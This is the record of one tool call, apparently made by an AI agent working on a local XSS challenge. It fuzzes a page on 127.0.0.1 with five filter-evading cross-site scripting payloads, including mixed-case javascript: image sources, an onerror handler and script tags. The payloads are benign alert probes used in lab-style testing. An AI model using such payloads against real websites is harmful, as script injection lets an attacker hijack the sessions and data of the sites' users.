# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"query":{"name":"{{params(payload)}}"},"regexp-match":"solution-text'\u003e([^\u003c]{0,120})|solution-text\"\u003e([^\u003c]{0,120})","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cIMG SRC=JaVaScRiPt:alert('XSS')\u003e","\u003ciMg sRc=x oNeRrOr=alert('XSS')\u003e","\u003cscript \u003ealert('XSS')\u003c/script\u003e","\u003cscript/xss src=x\u003e","\u003cSCRIPT/XSS SRC=x\u003e"]}},"identifier":"xss_mixed_case_v2"}
```

